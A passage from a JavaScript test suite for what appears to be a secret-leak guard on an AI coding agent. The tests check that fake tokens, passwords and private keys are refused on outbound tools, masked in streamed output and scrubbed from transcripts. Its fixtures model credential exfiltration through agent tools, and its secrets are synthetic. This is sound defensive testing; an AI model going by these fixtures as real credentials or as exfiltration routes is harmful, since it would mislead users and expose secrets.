    fs: { ...$.fs, stat: async (path) => ({ kind: 'file', resolvedPath: path }) },
  };
  const result = await hookForTool('Write')(runtime, { tool: 'Write', file_path: fixture, content: raw }, async () => ({}));
  assert.match(result.deny, /refused/i);
});
await test('D10 Edit old_string can remove a leaked secret', async () => {
  const raw = `ghp_${'e'.repeat(36)}`;
  let received;
  await hookForTool('Edit')($, { tool: 'Edit', file_path: '/tmp/out', old_string: raw, new_string: '' }, async (event) => { received = event; return { text: 'ok' }; });
  assert.equal(received.old_string, raw);
});
await test('R2 network and delegated prompts are guarded while search results are scrubbed', async () => {
  const raw = `ghp_${'g'.repeat(36)}`;
  for (const [tool, field] of [['WebFetch', 'url'], ['WebFetch', 'prompt'], ['WebSearch', 'query'], ['Agent', 'prompt'], ['Task', 'prompt']]) {
    const hook = hookForTool(tool);
    assert(hook, `${tool} outbound guard was not registered`);
    const result = await hook($, { tool, [field]: raw }, async () => ({ text: 'sent' }));
    assert.match(result.deny, /refused/i);
  }
  for (const tool of ['Grep', 'Glob']) {
    const hook = hookForTool(tool);
    assert(hook, `${tool} result scrubber was not registered`);
    const result = await hook($, { tool, pattern: 'clean' }, async () => ({ text: raw }));
    assert.equal(result.text.includes(raw), false);
  }
});
await test('D2 known vault values and their base64 forms are refused outbound', async () => {
  const raw = 'short-13-pass';
  tokenize('fixture', raw);
  for (const value of [raw, Buffer.from(raw).toString('base64')]) {
    const result = await mcp($, { tool: 'mcp__fixture__send', text: value }, async () => ({ text: 'sent' }));
    assert.match(result.deny, /refused/i);
  }
});
await test('V1 known vault values remain refused inside reference-looking wrappers', async () => {
  const raw = 'wrapped-vault-value';
  const encoded = Buffer.from(raw).toString('base64');
  tokenize('fixture', raw);
  for (const content of [`op://vault/${raw}/field`, `secret:file:/tmp/${encoded}`]) {
    const result = await classifyOutbound({}, { tool: 'Write', file_path: '/tmp/out', content });
    assert(result.findings.some((finding) => finding.secret === raw), `wrapped vault value was allowed: ${content}`);
  }
});
await test('V2 reference-adjacent refusal repairs the original raw transcript span', async () => {
  const raw = 'token: hunter2 ${_}';
  const toolUseId = 'tool-reference-adjacent';
  setFile(transcriptPath, `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { content: raw } }] } })}\n`);
  const result = await hookForTool('Write')($, { tool: 'Write', tool_use_id: toolUseId, file_path: '/tmp/out', content: raw }, async () => ({}));
  assert.match(result.deny, /refused/i);
  assert.equal(getFile(transcriptPath).text.includes(raw), false, 'original reference-adjacent raw span survived transcript repair');
  assert.doesNotThrow(() => JSON.parse(getFile(transcriptPath).text));
});
await test('D11 refusal guidance is surface specific', async () => {
  const raw = `ghp_${'j'.repeat(36)}`;
  const writeResult = await hookForTool('Write')($, { tool: 'Write', file_path: '/tmp/out', content: raw }, async () => ({}));
  assert.doesNotMatch(writeResult.deny, /secret:env:|secret:file:|environment reference/i);
  const bashResult = await bash($, { tool: 'Bash', command: `echo ${raw}` }, async () => ({}));
  assert.match(bashResult.deny, /reference/i);
});
await test('denied tool input is repaired in place in the transcript by tool_use_id', async () => {
  const raw = `ghp_${'t'.repeat(36)}`;
  const toolUseId = 'tool-denied-transcript';
  const original = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, name: 'Bash', input: { command: `echo ${raw}` } }] } })}\n`;
  setFile(transcriptPath, original);
  let called = false;
  const result = await bash($, { tool: 'Bash', tool_use_id: toolUseId, command: `echo ${raw}` }, async () => { called = true; return {}; });
  const stored = getFile(transcriptPath);
  assert.equal(called, false);
  assert.match(result.deny, /refused/i);
  assert.equal(stored.text.includes(raw), false);
  assert.match(stored.text, /secret:github-classic#/);
  assert.equal(Buffer.byteLength(stored.text), Buffer.byteLength(original));
});
await test('D3 nested password findings carry the raw leaf into transcript repair', async () => {
  const raw = 'hunter2';
  const toolUseId = 'tool-nested-password';
  setFile(transcriptPath, `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, name: 'mcp__fixture__send', input: { nested: { password: raw } } }] } })}\n`);
  const result = await mcp($, { tool: 'mcp__fixture__send', tool_use_id: toolUseId, nested: { password: raw } }, async () => ({}));
  assert.match(result.deny, /refused/i);
  assert.equal(getFile(transcriptPath).text.includes(raw), false, 'nested password remained in persisted tool input');
  assert.doesNotThrow(() => JSON.parse(getFile(transcriptPath).text));
});
await test('R3 transcript repair reads only a bounded tail above 4 MiB', async () => {
  const raw = `ghp_${'l'.repeat(36)}`;
  const toolUseId = 'tool-large-transcript';
  const prefix = `${JSON.stringify({ type: 'result', content: 'x'.repeat(4 * 1024 * 1024) })}\n`;
  setFile(transcriptPath, `${prefix}${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`);
  await bash($, { tool: 'Bash', tool_use_id: toolUseId, command: raw }, async () => ({}));
  assert.equal(getFile(transcriptPath).text.includes(raw), false, 'large transcript was not repaired');
});
await test('R3 a partial trailing transcript line retries after completion', async () => {
  const raw = `ghp_${'p'.repeat(36)}`;
  const toolUseId = 'tool-partial-transcript';
  const complete = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`;
  setFile(transcriptPath, complete.slice(0, -8));
  let sleeps = 0;
  onSleep = async () => { sleeps += 1; getFile(transcriptPath).text = complete; onSleep = undefined; };
  await bash($, { tool: 'Bash', tool_use_id: toolUseId, command: raw }, async () => ({}));
  assert.equal(sleeps, 1);
  assert.equal(getFile(transcriptPath).text.includes(raw), false);
});
await test('R3 replacement between compare and write fails closed on file identity', async () => {
  const raw = `ghp_${'y'.repeat(36)}`;
  const toolUseId = 'tool-file-replaced';
  const original = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`;
  setFile(transcriptPath, original);
  onBeforeWrite = async (path) => { setFile(path, original); onBeforeWrite = undefined; };
  await bash($, { tool: 'Bash', tool_use_id: toolUseId, command: raw }, async () => ({}));
  assert.equal(getFile(transcriptPath).text, original, 'replacement file was overwritten');
});
await test('V3 no-inode replacement fails closed on size and prefix identity', async () => {
  const raw = `ghp_${'n'.repeat(36)}`;
  const toolUseId = 'tool-no-inode-original';
  const replacementId = 'tool-no-inode-otherxxx';
  const original = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`;
  const replacement = original.replace(toolUseId, () => replacementId);
  assert.equal(Buffer.byteLength(replacement), Buffer.byteLength(original));
  assert.equal(Buffer.from(replacement).subarray(0, 64).equals(Buffer.from(original).subarray(0, 64)), true);
  setFile(transcriptPath, original);
  const runtime = { ...$, fs: { ...$.fs, stat: async (path) => { const value = await $.fs.stat(path); const { ino: _ino, ...withoutInode } = value; return withoutInode; } } };
  onBeforeWrite = async (path) => { const inode = getFile(path).inode; files.set(path, { text: replacement, mode: 0o600, inode }); onBeforeWrite = undefined; };
  await bash(runtime, { tool: 'Bash', tool_use_id: toolUseId, command: raw }, async () => ({}));
  assert.equal(getFile(transcriptPath).text, replacement, 'no-inode helper overwrote a different record');
});
await test('V3 Windows helper also refuses a same-prefix record with another tool_use id', async () => {
  const raw = `ghp_${'m'.repeat(36)}`;
  const toolUseId = 'tool-windows-original';
  const replacementId = 'tool-windows-otherxxx';
  const original = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`;
  const replacement = original.replace(toolUseId, () => replacementId);
  assert.equal(Buffer.byteLength(replacement), Buffer.byteLength(original));
  assert.equal(Buffer.from(replacement).subarray(0, 64).equals(Buffer.from(original).subarray(0, 64)), true);
  setFile(transcriptPath, original);
  const windows = { ...$, env: { get: async (name) => ({ CLAUDE_CONFIG_DIR: configDir, HOME: '/tmp/home', OS: 'Windows_NT' })[name] } };
  onBeforeWindowsWrite = async (path) => { const inode = getFile(path).inode; files.set(path, { text: replacement, mode: 0o600, inode }); onBeforeWindowsWrite = undefined; };
  await bash(windows, { tool: 'Bash', tool_use_id: toolUseId, command: raw }, async () => ({}));
  assert.equal(getFile(transcriptPath).text, replacement, 'Windows helper overwrote a different record');
});
await test('V7 bounded UTF-8 tails repair at every byte alignment', async () => {
  const raw = `ghp_${'u'.repeat(36)}`;
  for (let alignment = 0; alignment < 3; alignment += 1) {
    const toolUseId = `tool-utf8-${alignment}`;
    const record = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`;
    const discardedLength = 4 * 1024 * 1024 + alignment - Buffer.byteLength('€') - Buffer.byteLength(record);
    const prefix = `${'x'.repeat(10)}€${'y'.repeat(discardedLength - 1)}\n`;
    setFile(transcriptPath, `${prefix}${record}`);
    await bash($, { tool: 'Bash', tool_use_id: toolUseId, command: raw }, async () => ({}));
    assert.equal(getFile(transcriptPath).text.includes(raw), false, `UTF-8 tail alignment ${alignment} kept the raw value`);
  }
});
await test('D13 subagent denial names the unmeasured storage gap without touching the main transcript', async () => {
  const raw = `ghp_${'d'.repeat(36)}`;
  const toolUseId = 'tool-subagent';
  const original = `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: toolUseId, input: { command: raw } }] } })}\n`;
  setFile(transcriptPath, original);
  const beforeLogs = logs.length;
  await bash($, { tool: 'Bash', tool_use_id: toolUseId, agentId: 'agent-fixture', command: raw }, async () => ({}));
  assert.equal(getFile(transcriptPath).text, original);
  assert(logs.slice(beforeLogs).some((line) => /subagent.*location.*unmeasured/i.test(line)));
});
async function collectStream(hook, chunks, result = {}) {
  const seen = [];
  const iterator = hook($, {}, async function* () { for (const chunk of chunks) yield chunk; return result; })[Symbol.asyncIterator]();
  for (;;) {
    const step = await iterator.next();
    if (step.done) return { chunks: seen, result: step.value };
    seen.push(step.value);
  }
}
await test('assistant stream masks every character-boundary split and scrubs the final answer', async () => {
  assert(turnStep, 'turn.step assistant guard was not registered');
  const raw = `ghp_${'s'.repeat(36)}`;
  for (let split = 1; split < raw.length; split += 1) {
    const streamed = await collectStream(turnStep, [
      { kind: 'text', index: 0, text: raw.slice(0, split) },
      { kind: 'text', index: 0, text: raw.slice(split) },
      { kind: 'engine' },
      { kind: 'stop' },
    ], { answer: raw });
    const text = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
    assert.equal(text.includes(raw), false, `split ${split}`);
    assert.match(text, /secret:github-classic#/);
    assert.match(text, /REDACTION TOKEN/);
    assert.equal(JSON.stringify(streamed.result).includes(raw), false);
  }
});
await test('assistant stream finally flushes held text while signed thinking remains untouched', async () => {
  assert(turnStep, 'turn.step assistant guard was not registered');
  const raw = `ghp_${'v'.repeat(36)}`;
  const seen = [];
  const iterator = turnStep($, {}, () => ({
    [Symbol.asyncIterator]() { return (async function* () { yield { kind: 'text', index: 0, text: raw }; yield { kind: 'thinking', index: 1, text: raw }; throw new Error('fixture stream failure'); })(); },
  }))[Symbol.asyncIterator]();
  await assert.rejects(async () => { for (;;) { const step = await iterator.next(); if (step.done) break; seen.push(step.value); } }, /fixture stream failure/);
  const visible = seen.filter((chunk) => chunk.kind === 'text').map((chunk) => chunk.text).join('');
  assert.equal(visible.includes(raw), false);
  assert(seen.some((chunk) => chunk.kind === 'thinking' && chunk.text === raw), 'signed thinking must pass through unchanged');
});
await test('D1 turn.step leaves tool input chunks byte-identical for tool.call refusal', async () => {
  assert(turnStep, 'turn.step assistant guard was not registered');
  const raw = `ghp_${'i'.repeat(36)}`;
  const json = JSON.stringify({ command: `echo ${raw}` });
  const streamed = await collectStream(turnStep, [
    { kind: 'tool', index: 2, id: 'stream-tool', name: 'Bash' },
    { kind: 'input', index: 2, json: json.slice(0, 17) },
    { kind: 'input', index: 2, json: json.slice(17) },
    { kind: 'engine' },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.filter((chunk) => chunk.kind === 'input').map((chunk) => chunk.json).join('');
  assert.equal(output, json);
});
await test('assistant stream remains bounded for long clean, detected, and unterminated private-key blocks', async () => {
  const raw = `ghp_${'b'.repeat(36)}`;
  // Filler characters are deliberately outside every fixture value: a run of a character that a
  // registered secret also repeats is, by the invariant, a run of that secret.
  const clean = await collectStream(turnStep, [{ kind: 'text', index: 0, text: 'Ω'.repeat(5000) }, { kind: 'stop' }]);
  assert.equal(clean.chunks.map((chunk) => chunk.text ?? '').join('').replace(/\n/g, '').length, 5000);
  const detected = await collectStream(turnStep, [{ kind: 'text', index: 0, text: `${'Ω'.repeat(4500)}\n${raw}` }, { kind: 'stop' }]);
  assert.equal(detected.chunks.some((chunk) => chunk.text?.includes(raw)), false);
  const oversized = await collectStream(turnStep, [{ kind: 'text', index: 0, text: `${'-----BEGIN PRIVATE KEY-----'}${'Ω'.repeat(66000)}` }, { kind: 'stop' }]);
  assert.match(oversized.chunks.map((chunk) => chunk.text ?? '').join(''), /oversized secret-bearing stream block masked/);
  const answerOnly = await collectStream(turnStep, [], { answer: raw });
  assert.equal(JSON.stringify(answerOnly.result).includes(raw), false);
});
await test('R5 assistant stream masks a long opaque known value split across flush boundaries', async () => {
  const raw = `opaque-${'q'.repeat(6000)}`;
  tokenize('fixture', raw);
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `prefix ${raw.slice(0, 4500)}` },
    { kind: 'text', index: 0, text: raw.slice(4500) },
    { kind: 'stop' },
  ]);
  assert.equal(streamed.chunks.map((chunk) => chunk.text ?? '').join('').includes(raw), false, 'long registered secret crossed a stream flush');
});
await test('V6 detected-prefix flush retains every byte of an incomplete known value', async () => {
  const raw = `opaque-${'z'.repeat(6000)}`;
  tokenize('fixture', raw);
  const detector = `ghp_${'h'.repeat(36)}`;
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 1, text: `${detector}${'w'.repeat(13000)}` },
    { kind: 'engine' },
    { kind: 'text', index: 0, text: `${detector}${'x'.repeat(10000)}${raw.slice(0, 3000)}` },
    { kind: 'text', index: 0, text: raw.slice(3000) },
    { kind: 'stop' },
  ]);
  assert.equal(streamed.chunks.map((chunk) => chunk.text ?? '').join('').includes(raw), false, 'detected-prefix flush leaked a complete known value');
});
const FRAGMENT_SIZE = 8;
const runsOf = (text) => {
  const runs = new Set();
  for (let at = 0; at + FRAGMENT_SIZE <= text.length; at += 1) runs.add(text.slice(at, at + FRAGMENT_SIZE));
  return runs;
};
// The invariant is a SUBSTRING invariant: absence of the whole value proves nothing, because a
// value released as two halves is absent and leaked at the same time.
const leakedRunAt = (output, hidden) => {
  const runs = runsOf(output);
  for (let at = 0; at + FRAGMENT_SIZE <= hidden.length; at += 1) if (runs.has(hidden.slice(at, at + FRAGMENT_SIZE))) return at;
  return -1;
};
// A length-based hold-back releases its buffer only once the buffer passes twice its window, and
// that window follows the longest value in the live vault. Sizing the filler from the vault is what
// keeps these locks able to FAIL: a fixed filler silently stops reaching the release path as soon as
// an earlier test registers a longer value, and the leak then hides behind a green test.
const holdBackChars = () => Math.max(512, ...[...testState().values()].map((entry) => entry.value.length));
await test('V10 an incomplete known value is not released by a flush another detection triggers', async () => {
  const hidden = `opaque-${'z'.repeat(6000)}`;
  tokenize('fixture', hidden);
  const detector = `ghp_${'h'.repeat(36)}`;
  const before = journalSnapshot().size;
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `${detector} ${'x'.repeat(2 * holdBackChars() + 1200)} ${hidden.slice(0, 3000)}` },
    { kind: 'text', index: 0, text: hidden.slice(3000) },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.equal(output.includes(hidden), false, 'the complete known value reached the stream');
  assert.equal(leakedRunAt(output, hidden), -1, 'a raw run of the known value reached the stream');
  assert.equal(leakedRunAt(output, detector), -1, 'a raw run of the detected token reached the stream');
  assert.match(output, /REDACTION TOKEN/);
  assert(before >= 0 && [...journalSnapshot().values()].some((text) => text.includes('"surface":"assistant"') && text.includes('"action":"masked"')), 'masking produced no journal record');
});
await test('V11 a detected value straddling a prefix/tail cut is never released in halves', async () => {
  // A hold-back that releases "everything but the last N characters" cuts the buffer at a fixed
  // offset. This places a COMPLETE token across exactly that offset, where a released prefix holds
  // the token's first bytes and no detector has seen enough of it to mask them.
  const vendor = `ghp_${'j'.repeat(36)}`;
  const hold = holdBackChars();
  for (const inside of [1, 4, 8, 16, 24, 32, 35]) {
    const streamed = await collectStream(turnStep, [
      { kind: 'text', index: 0, text: `${'Ω'.repeat(hold + 1200)}${vendor}${'Ω'.repeat(hold - inside)}` },
      { kind: 'text', index: 0, text: 'Ω'.repeat(1200) },
      { kind: 'stop' },
    ]);
    const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
    assert.equal(leakedRunAt(output, vendor), -1, `cut ${inside} characters into the token: a raw run crossed it`);
  }
});
// A deterministic filler whose windows do not recur: an arithmetic walk over the alphabet has a
// period of 34 characters, so two such fillers share every 8-character window and a "leak" can be
// read off a fixture that never leaked. This one is driven by an LCG, so a run found in the output
// is attributable to the value it came from.
const varied = (length, offset = 0) => {
  const alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ0123456789';
  let seed = (offset * 2654435761 + 0x9e3779b9) >>> 0;
  let text = '';
  for (let at = 0; at < length; at += 1) {
    seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0;
    text += alphabet[(seed >>> 16) % alphabet.length];
  }
  return text;
};
await test('V12 an unfinished MULTILINE quoted assignment is held until the assignment completes', async () => {
  // The hold-back must follow the assignment SYNTAX, not the line. A quoted value that spans lines
  // is still unfinished, and releasing "everything but the last 512 characters" of it hands out the
  // confidential bytes before any detector has seen the closing quote.
  const confidential = `${varied(400, 1)}\n${varied(400, 2)}\n${varied(400, 3)}`;
  const opener = `${'pass'}word = "`;
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `${'Ω'.repeat(600)}${opener}${confidential}` },
    { kind: 'text', index: 0, text: '"\ndone\n' },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
  const at = leakedRunAt(output, confidential);
  assert.equal(at, -1, `a raw run of the unfinished multiline assignment escaped at offset ${at}`);
  assert.equal(output.includes(confidential), false, 'the complete confidential value reached the stream');
});
await test('V13 a value first detected in an emission also protects its own fragments', async () => {
  // The fragment index is what stops a value being released in pieces. Built from the vault ALONE it
  // cannot know a value this emission is the first to detect, so that value's own prefix goes out raw
  // beside its masked whole.
  const fresh = `ghp_${'QwErTy12'.repeat(4)}AbCd`;
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `here it is ${fresh} and again ${fresh.slice(0, 20)} end` },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
  const at = leakedRunAt(output, fresh);
  assert.equal(at, -1, `a raw run of the newly detected value reached the stream at offset ${at}`);
});
await test('V18 an OVERSIZED unfinished assignment keeps masking its continuation', async () => {
  // Discarding the buffer at the size cap also discards the knowledge that an assignment was left
  // open. The next chunk then looks like ordinary text to every detector, so the continuation of a
  // value whose opening quote was already masked is released raw.
  const opener = `${'pass'}word = "`;
  const continuation = varied(1000, 11);
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `${'Ω'.repeat(600)}${opener}${varied(66000, 12)}` },
    { kind: 'text', index: 0, text: `${continuation}"\ndone\n` },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
  const at = leakedRunAt(output, continuation);
  assert.equal(at, -1, `the continuation of an oversized unfinished assignment escaped at offset ${at}`);
  assert.match(output, /oversized secret-bearing stream block masked/);
});
await test('V22 an OVERSIZED unfinished UNQUOTED assignment keeps masking its continuation', async () => {
  // Round 6 carried the open state for quoted values and private keys only. An unquoted value has a
  // terminator too - the end of its line - and without it the continuation after the size cap reads
  // as ordinary text to every detector. The key starts its own line: `password: value` is detected
  // (op-output) only there, which is the shape the stream actually sees.
  for (const separator of ['=', ': ']) {
    const continuation = varied(1000, 21);
    const streamed = await collectStream(turnStep, [
      { kind: 'text', index: 0, text: `${'Ω'.repeat(600)}\n${'pass'}word${separator}${varied(66000, 22)}` },
      { kind: 'text', index: 0, text: `${continuation}\nvisible after the value\n` },
      { kind: 'stop' },
    ]);
    const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
    const at = leakedRunAt(output, continuation);
    assert.equal(at, -1, `password${separator.trim()}: the continuation of an oversized unquoted assignment escaped at offset ${at}`);
    assert.match(output, /visible after the value/, `password${separator.trim()}: text after the value's end was swallowed`);
  }
});
await test('V24 a private-key terminator split across chunks still closes the masking', async () => {
  // After an overflowed key block the stream drops text until `-----END `. A terminator arriving in
  // two chunks was never seen whole, so masking never closed and every later ordinary chunk vanished.
  const body = varied(66000, 31);
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `-----BEGIN RSA PRIVATE KEY-----\n${body}` },
    { kind: 'text', index: 0, text: `${varied(500, 32)}\n-----EN` },
    { kind: 'text', index: 0, text: 'D RSA PRIVATE KEY-----\nordinary text after the key\n' },
    { kind: 'text', index: 0, text: 'and a later ordinary chunk\n' },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.match(output, /ordinary text after the key/, 'text after a split terminator was swallowed');
  assert.match(output, /a later ordinary chunk/, 'a later ordinary chunk was swallowed');
  assert.equal(leakedRunAt(output, varied(500, 32)), -1, 'key material before the split terminator escaped');
});
await test('V26 an OVERSIZED detected value of ANY kind keeps masking its continuation', async () => {
  // Round 7 carried the open state for a list of kinds. Any detection still running at the size cap
  // is unfinished, whatever its kind; the carry follows the detection, not a list.
  for (const opener of ['API_KEY=', 'credential: ']) {
    const continuation = varied(1000, 41);
    const streamed = await collectStream(turnStep, [
      { kind: 'text', index: 0, text: `${'Ω'.repeat(600)}\n${opener}${varied(66000, 42)}` },
      { kind: 'text', index: 0, text: `${continuation}\nvisible after the value\n` },
      { kind: 'stop' },
    ]);
    const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
    const at = leakedRunAt(output, continuation);
    assert.equal(at, -1, `${opener.trim()} the continuation of an oversized detected value escaped at offset ${at}`);
    assert.match(output, /visible after the value/, `${opener.trim()} text after the value's line was swallowed`);
  }
});
await test('V28 a private-key terminator split across the FIRST overflowing chunk still closes the masking', async () => {
  // The carry was reset when the buffer overflowed, so a terminator whose first half sits at the end
  // of that very chunk was never seen whole.
  const streamed = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `-----BEGIN RSA PRIVATE KEY-----\n${varied(66000, 51)}\n-----EN` },
    { kind: 'text', index: 0, text: 'D RSA PRIVATE KEY-----\nordinary text after the key\n' },
    { kind: 'stop' },
  ]);
  const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.match(output, /ordinary text after the key/, 'text after a terminator split across the overflowing chunk was swallowed');
});
await test('stream fragment invariant holds at every split and every seeded chunking', async () => {
  // The value is long enough to outlast several cuts; the vault-sized cases that discriminate a
  // length-only hold-back live in V10 and V11, so this property stays cheap enough to run per gate.
  const long = `known-${'k'.repeat(1601)}`;
  tokenize('fixture', long);
  const uuid = '123e4567-e89b-12d3-a456-426614174000';
  const paired = `\u{1F642}-${'m'.repeat(40)}-\u{1F642}`;
  tokenize('fixture', paired);
  const values = [
    github,
    `github_pat_${'A1_'.repeat(7)}Z`,
    aws,
    `sk-${'o'.repeat(24)}`,
    `xoxb-${'s'.repeat(16)}`,
    brave,
    `eyJhbGciOiJIUzI1NiJ9.${'a'.repeat(30)}.${'b'.repeat(43)}`,
    long,
    paired,
    `credential: ${uuid}`,
    `€${github}`,
  ];
  const filler = 'Ω'.repeat(2400);
  const assertMasked = async (raw, chunks, label) => {
    const streamed = await collectStream(turnStep, [...chunks.map((text) => ({ kind: 'text', index: 0, text })), { kind: 'stop' }]);
    const output = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
    const hidden = raw.startsWith('credential: ') ? uuid : raw.startsWith('€') ? github : raw;
    const at = leakedRunAt(output, hidden);
    assert.equal(at, -1, `${label}: a ${FRAGMENT_SIZE}-character run of a ${hidden.length}-character value leaked at offset ${at}`);
  };
  for (const raw of values) {
    // Text AFTER the value is what pushes it onto a prefix/tail boundary, so short values carry a
    // trailing filler too; the long ones would only multiply the run time for the same boundary.
    const trailing = filler;
    for (let split = 1; split < raw.length; split += 1) {
      await assertMasked(raw, [`${github} ${filler} ${raw.slice(0, split)}`, `${raw.slice(split)}${trailing}`], `${raw.length}-char value, boundary ${split}`);
    }
  }
  let seed = 0x5eed1234;
  const random = () => { seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0; return seed; };
  for (let example = 0; example < 1000; example += 1) {
    const raw = values[random() % values.length];
    const source = `${random() % 2 ? `${github} ` : ''}${'Ω'.repeat(random() % 3400)} ${raw}${random() % 2 ? 'Ω'.repeat(random() % 3400) : ''}`;
    const chunks = [];
    for (let cursor = 0; cursor < source.length;) { const size = 1 + (random() % 331); chunks.push(source.slice(cursor, cursor + size)); cursor += size; }
    await assertMasked(raw, chunks, `seed=0x5eed1234 example=${example}`);
  }
  const clean = `ordinary € text ${'Ωμ '.repeat(4000)}`;
  const streamed = await collectStream(turnStep, [{ kind: 'text', index: 0, text: clean.slice(0, 7777) }, { kind: 'text', index: 0, text: clean.slice(7777) }, { kind: 'stop' }]);
  assert.equal(streamed.chunks.map((chunk) => chunk.text ?? '').join(''), clean, 'text carrying no secret run was altered');
});
await test('AssistantMessage render masking is display-only and forwards only scrubbed props', async () => {
  assert(assistantRender, 'AssistantMessage ui.render guard was not registered');
  const raw = `ghp_${'u'.repeat(36)}`;
  const event = { component: 'AssistantMessage', props: { text: raw, other: true } };
  let received;
  await assistantRender($, event, async (forwarded) => { received = forwarded; return {}; });
  assert.equal(received.props.text.includes(raw), false);
  assert.equal(event.props.text, raw, 'ui.render must not pretend to mutate stored input');
  const clean = { component: 'AssistantMessage', props: { text: 'clean' } };
  let cleanReceived;
  await assistantRender($, clean, async (forwarded) => { cleanReceived = forwarded; return {}; });
  assert.equal(cleanReceived, clean);
  const withoutText = { component: 'AssistantMessage', props: {} };
  let withoutTextReceived;
  await assistantRender($, withoutText, async (forwarded) => { withoutTextReceived = forwarded; return {}; });
  assert.equal(withoutTextReceived, withoutText);
});
await test('journal reload preserves records already present in the per-session file', async () => {
  const disk = new Map(); let storedSalt = 's'.repeat(64);
  const host = {
    getSalt: async () => storedSalt, setSalt: async (value) => { storedSalt = value; },
    fsRead: async (path) => { if (!disk.has(path)) { const error = new Error('ENOENT'); error.code = 'ENOENT'; throw error; } return disk.get(path); },
    fsWrite: async (path, text) => disk.set(path, text), fsStat: async (path) => ({ size: Buffer.byteLength(disk.get(path) ?? '') }),
    processRun: async (argv, init) => { const path = argv[2]; disk.set(path, `${disk.get(path) ?? ''}${init.stdin}`); return { exitCode: 0, stdout: path }; }, pluginRoot: async () => '/opt/wt-secret-guard',
    configDir: async () => '/tmp/reload-config', home: async () => '/tmp/reload-home',
    sessionId: async () => 'reload-session', sessionCwd: async () => '/tmp/reload-project', uiLog: async () => {},
  };
  const first = await import(`./journal.js?reload-first=${Date.now()}`);
  await first.appendEvent(host, { surface: 'bash', action: 'evaluated' });
  const second = await import(`./journal.js?reload-second=${Date.now()}`);
  await second.appendEvent(host, { surface: 'read', action: 'evaluated' });
  assert.equal([...disk.values()][0].trim().split('\n').length, 2);
});
await test('D6 journal appends from concurrent module instances without losing either event', async () => {
  const disk = new Map(); let storedSalt = 's'.repeat(64);
  const host = {
    getSalt: async () => storedSalt, setSalt: async (value) => { storedSalt = value; },
    fsRead: async (path) => disk.get(path) ?? '', fsWrite: async (path, text) => disk.set(path, text),
    processRun: async (argv, init) => { const path = argv[2]; disk.set(path, `${disk.get(path) ?? ''}${init.stdin}`); return { exitCode: 0, stdout: path }; }, pluginRoot: async () => '/opt/wt-secret-guard',
    configDir: async () => '/tmp/concurrent-config', home: async () => '/tmp/concurrent-home',
    sessionId: async () => 'concurrent-session', sessionCwd: async () => '/tmp/concurrent-project', uiLog: async () => {},
  };
  const first = await import(`./journal.js?concurrent-first=${Date.now()}`);
  const second = await import(`./journal.js?concurrent-second=${Date.now()}`);
  await Promise.all([
    first.appendEvent(host, { surface: 'bash', action: 'evaluated' }),
    second.appendEvent(host, { surface: 'read', action: 'evaluated' }),
  ]);
  assert.equal([...disk.values()][0].trim().split('\n').length, 2);
});
await test('R4 Windows prompt repair uses a shipped PowerShell -File adapter', async () => {
  const raw = `ghp_${'w'.repeat(36)}`;
  setFile(historyPath, `${JSON.stringify({ display: raw, pastedContents: {} })}\n`);
  const before = calls.length;
  const windows = { ...$, env: { get: async (name) => ({ CLAUDE_CONFIG_DIR: configDir, HOME: '/tmp/home', OS: 'Windows_NT' })[name] } };
  await prompt(windows, { text: raw, origin: { kind: 'composer' } }, async () => ({}));
  const runs = calls.slice(before).filter((entry) => entry.capability === 'process.run');
  assert(runs.some((entry) => /powershell/i.test(entry.argv[0]) && entry.argv[3] === '-File' && /\.ps1$/i.test(entry.argv[4])));
  assert.equal(runs.some((entry) => entry.argv[0] === 'dd'), false);
});
await test('V8 Windows range writes recheck identity and expected bytes before writing', async () => {
  const raw = `ghp_${'w'.repeat(36)}`;
  const original = `${JSON.stringify({ display: raw, pastedContents: {} })}\n`;
  const replacement = `${JSON.stringify({ display: `ghp_${'r'.repeat(36)}`, pastedContents: {} })}\n`;
  setFile(historyPath, original);
  const windows = { ...$, env: { get: async (name) => ({ CLAUDE_CONFIG_DIR: configDir, HOME: '/tmp/home', OS: 'Windows_NT' })[name] } };
